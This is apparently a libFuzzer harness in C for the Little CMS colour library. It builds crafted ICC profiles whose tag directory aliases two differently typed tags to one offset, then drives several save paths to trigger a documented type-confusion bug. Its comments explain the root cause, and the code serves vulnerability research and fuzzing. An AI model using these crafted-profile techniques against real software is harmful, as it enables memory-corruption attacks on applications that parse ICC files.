#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

#include "lcms2.h"

/* Silence the library's error handler so we stay fast and don't spam. */
static void quiet_handler(cmsContext id, cmsUInt32Number code, const char *text) {
    (void)id; (void)code; (void)text;
}

static void init_once(void) {
    static int done = 0;
    if (!done) {
        cmsSetLogErrorHandler(quiet_handler);
        done = 1;
    }
}

/* Store a big-endian 32-bit value. */
static void put_be32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)(v >> 24);
    p[1] = (uint8_t)(v >> 16);
    p[2] = (uint8_t)(v >> 8);
    p[3] = (uint8_t)(v);
}

/*
 * H1 variant harness.
 *
 * Root cause: cmsReadTag returns a cooked (cached) tag object without checking
 * that the object's real type matches what the requested signature supports.
 * When two directory entries share the same file offset, _cmsReadHeader links
 * them; reading the "destination" signature returns the already-cooked object
 * built for the first signature's type. SaveTags then picks the writer from the
 * destination signature's descriptor and casts the object to the wrong type.
 *
 * This harness builds the aliasing container itself: a valid 'acsp' profile
 * header, a tag directory where two entries point at the SAME offset but carry
 * DIFFERENT signatures (one that cooks into a pipeline from an mft1/mft2 body,
 * plus a desc/rXYZ/wtpt/psid alias whose writer expects a completely different
 * type). Then it reads every tag (to cook the first one), reads the alias
 * (taking the cached path), optionally re-attaches it with cmsWriteTag, and
 * saves through a NEW route: cmsSaveProfileToStream (temp FILE*) and
 * cmsCloseProfile on a write-mode handle.
 *
 * The fuzzer owns: the two signatures, the body type signature, the LUT body
 * bytes, the profile version, and whether the alias is re-attached. The PoC
 * (an 'acsp' profile that aliases A2B0 to psid) remains a valid seed because we
 * keep the same bytes->API mapping for the payload region.
 */

#define HDR_SIZE 128u

int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {
    init_once();

    if (size < 24) return 0;

    /* Carve control fields from the head of the fuzz input. The fuzzer gets
     * the whole range of these fields; we do not clamp them to "safe" values. */
    const uint8_t *cur = data;
    size_t rem = size;

    /* Destination (alias) signature index: which "wrong type" writer to hit. */
    uint8_t alias_sel = cur[0];
    /* Source body type selector: what the shared offset really decodes as. */
    uint8_t body_sel  = cur[1];
    /* Profile version nibble (affects DecideType callbacks). */
    uint8_t ver_sel   = cur[2];
    /* Whether to re-attach the aliased tag via cmsWriteTag before saving. */
    uint8_t rewrite   = cur[3];
    /* Raw-tag / tag-count knobs. */
    uint8_t path_sel  = cur[4];
    cur += 8; rem -= 8;

    /* The remaining bytes form the "body" the LUT/tag reader parses.
     * Keep direct bytes->API mapping: the payload is spliced into the tag
     * body region, same as the PoC supplies its tag content. */
    const uint8_t *body = cur;
    size_t body_len = rem;

    /* Choose the source type signature placed at the shared offset. This is
     * what gets cooked first and determines the real in-memory object type. */
    static const uint32_t source_types[] = {
        0x6D667431u, /* 'mft1' -> Type_LUT8_Read -> cmsPipeline (as in the PoC) */
        0x6D667432u, /* 'mft2' -> Type_LUT16_Read -> cmsPipeline */
        0x6D414220u, /* 'mAB ' -> Type_LUTA2B_Read -> cmsPipeline */
        0x6D424120u, /* 'mBA ' -> Type_LUTB2A_Read -> cmsPipeline */
        0x6D706574u, /* 'mpet' -> Type_MPE_Read -> cmsPipeline */
        0x63757276u, /* 'curv' -> Type_Curve_Read -> cmsToneCurve */
        0x58595A20u, /* 'XYZ ' -> Type_XYZ_Read -> cmsCIEXYZ */
    };
    uint32_t src_type = source_types[body_sel % (sizeof(source_types)/sizeof(source_types[0]))];

    /* Destination (alias) tag signature: a tag whose descriptor's writer and
     * DecideType expect a DIFFERENT object type than src_type produces. This is
     * the whole point of H1 - the type confusion happens in a non-psid writer. */
    static const uint32_t alias_tags[] = {
        0x64657363u, /* 'desc' cmsSigProfileDescriptionTag -> Text/MLU writer */
        0x63707274u, /* 'cprt' cmsSigCopyrightTag -> Text/MLU writer */
        0x77747074u, /* 'wtpt' cmsSigMediaWhitePointTag -> XYZ writer */
        0x7258595Au, /* 'rXYZ' cmsSigRedColorantTag -> XYZ writer */
        0x6758595Au, /* 'gXYZ' cmsSigGreenColorantTag -> XYZ writer */
        0x7073696Du, /* 'psid' cmsSigProfileSequenceIdTag -> SeqID writer (PoC) */
        0x41324230u, /* 'A2B0' cmsSigAToB0Tag -> LUT writer */
        0x6B545243u, /* 'kTRC' cmsSigGrayTRCTag -> curve writer */
    };
    uint32_t alias_sig = alias_tags[alias_sel % (sizeof(alias_tags)/sizeof(alias_tags[0]))];

    /* The "source" directory signature (the one cooked first). Use A2B0 as the
     * default source container, which naturally holds LUT/pipeline types. */
    uint32_t src_sig = 0x41324230u; /* 'A2B0' */
    if (src_sig == alias_sig) {
        /* Avoid degenerate case: pick a different source signature. */
        src_sig = 0x42324130u; /* 'B2A0' */
    }

    /* Build the body block: a type signature header (8 bytes: type + reserved)
     * followed by the fuzzed payload. */
    size_t bodyblk_len = 8 + body_len;
    /* Pad the body a little so under-sized LUT reads still have slack. */
    if (bodyblk_len < 64) bodyblk_len = 64;

    /* Tag count: 2 (source + alias), optionally a third dummy to vary layout. */
    uint32_t tag_count = (path_sel & 1) ? 3u : 2u;

    size_t dir_bytes = 4 + (size_t)tag_count * 12; /* count + entries */
    size_t body_off = HDR_SIZE + dir_bytes;
    /* Round body_off up to 4-byte boundary. */
    body_off = (body_off + 3u) & ~3u;

    size_t total = body_off + bodyblk_len;
    uint8_t *prof = (uint8_t *)calloc(1, total);
    if (!prof) return 0;

    /* --- Profile header (128 bytes) --- */
    put_be32(prof + 0, (uint32_t)total);          /* profile size */
    /* 'acsp' magic at offset 36 */
    prof[36] = 'a'; prof[37] = 'c'; prof[38] = 's'; prof[39] = 'p';
    /* Device class / colorspaces - leave as fuzz-friendly defaults. */
    prof[12] = 'm'; prof[13] = 'n'; prof[14] = 't'; prof[15] = 'r'; /* 'mntr' */
    prof[16] = 'R'; prof[17] = 'G'; prof[18] = 'B'; prof[19] = ' '; /* data cs */
    prof[20] = 'X'; prof[21] = 'Y'; prof[22] = 'Z'; prof[23] = ' '; /* pcs */

    /* Version: byte at offset 8 is major; use the fuzzed nibble to flip
     * between v2 and v4 behaviour which drives DecideType callbacks. */
    prof[8] = (ver_sel & 1) ? 0x04 : 0x02;
    prof[9] = 0x00;

    /* --- Tag directory --- */
    uint8_t *dir = prof + HDR_SIZE;
    put_be32(dir, tag_count);
    dir += 4;

    /* Entry 0: the source signature at body_off (cooked first). */
    put_be32(dir + 0, src_sig);
    put_be32(dir + 4, (uint32_t)body_off);
    put_be32(dir + 8, (uint32_t)bodyblk_len);
    dir += 12;

    /* Entry 1: the ALIAS signature at the SAME offset/size -> TagLinked. */
    put_be32(dir + 0, alias_sig);
    put_be32(dir + 4, (uint32_t)body_off);
    put_be32(dir + 8, (uint32_t)bodyblk_len);
    dir += 12;

    if (tag_count == 3) {
        /* Entry 2: dummy second alias to the same offset, different sig. */
        put_be32(dir + 0, 0x64657363u ^ 0x01010101u); /* perturbed tag sig */
        put_be32(dir + 4, (uint32_t)body_off);
        put_be32(dir + 8, (uint32_t)bodyblk_len);
        dir += 12;
    }

    /* --- Body block: type signature + payload --- */
    uint8_t *bp = prof + body_off;
    put_be32(bp + 0, src_type);
    put_be32(bp + 4, 0); /* reserved */
    if (body_len > 0) {
        size_t cp = body_len;
        if (cp > bodyblk_len - 8) cp = bodyblk_len - 8;
        memcpy(bp + 8, body, cp);
    }

    /* Open the crafted profile from memory. */
    cmsHPROFILE hProfile = cmsOpenProfileFromMem(prof, (cmsUInt32Number)total);
    if (!hProfile) {
        free(prof);
        return 0;
    }

    /* Cook every tag in directory order: this cooks the source signature's
     * object first, so the alias read takes the cached (type-confused) path. */
    cmsUInt32Number n = cmsGetTagCount(hProfile);
    for (cmsUInt32Number i = 0; i < n; i++) {
        cmsTagSignature sig = cmsGetTagSignature(hProfile, i);
        if (sig == (cmsTagSignature)0) continue;
        (void)cmsReadTag(hProfile, sig);
    }

    /* Explicitly read the alias again to force the cached return path. */
    void *aliasPtr = cmsReadTag(hProfile, (cmsTagSignature)alias_sig);

    /* Optionally re-attach the (possibly type-confused) object under the alias
     * signature so SaveTags treats it as a cooked, user-modified tag. */
    if (rewrite & 1) {
        if (aliasPtr != NULL) {
            (void)cmsWriteTag(hProfile, (cmsTagSignature)alias_sig, aliasPtr);
        }
    }

    /* NEW ROUTE: save through cmsSaveProfileToStream (temp FILE*) instead of
     * the anchored cmsSaveProfileToMem/ToFile path. This drives the same
     * type-confused SaveTags/WritePositionTable/writer chain through a save
     * entry point no accepted harness exercises. */
    char fname[256];
    snprintf(fname, sizeof(fname), "/tmp/cmsh1.%d.icc", (int)getpid());
    FILE *fp = fopen(fname, "wb");
    if (fp) {
        (void)cmsSaveProfileToStream(hProfile, fp);
        fclose(fp);
        unlink(fname);
    }

    cmsCloseProfile(hProfile);

    /* SECOND NEW ROUTE: re-open fresh and exercise cmsCloseProfile's auto-save
     * on a write-mode handle populated from the type-confused cached tags.
     * We copy the cooked tags into a freshly created write-mode profile and let
     * cmsCloseProfile drive cmsSaveProfileToIOhandler on close. */
    {
        cmsHPROFILE hSrc = cmsOpenProfileFromMem(prof, (cmsUInt32Number)total);
        if (hSrc) {
            /* Cook source, then alias (cached path). */
            cmsUInt32Number m = cmsGetTagCount(hSrc);
            for (cmsUInt32Number i = 0; i < m; i++) {
                cmsTagSignature sig = cmsGetTagSignature(hSrc, i);
                if (sig == (cmsTagSignature)0) continue;
                (void)cmsReadTag(hSrc, sig);
            }
            void *p2 = cmsReadTag(hSrc, (cmsTagSignature)alias_sig);

            /* Build a placeholder write-mode profile and attach the confused
             * object under the alias signature, then auto-save on close. */
            cmsHPROFILE hDst = cmsCreateProfilePlaceholder(NULL);
            if (hDst) {
                if (p2 != NULL) {
                    (void)cmsWriteTag(hDst, (cmsTagSignature)alias_sig, p2);
                }
                /* Save through the memory entry point for a third route. */
                cmsUInt32Number need = 0;
                if (cmsSaveProfileToMem(hDst, NULL, &need) && need > 0 &&
                    need < (1u << 26)) {
                    void *mem = malloc(need);
                    if (mem) {
                        (void)cmsSaveProfileToMem(hDst, mem, &need);
                        free(mem);
                    }
                }
                cmsCloseProfile(hDst);
            }
            cmsCloseProfile(hSrc);
        }
    }

    free(prof);
    return 0;
}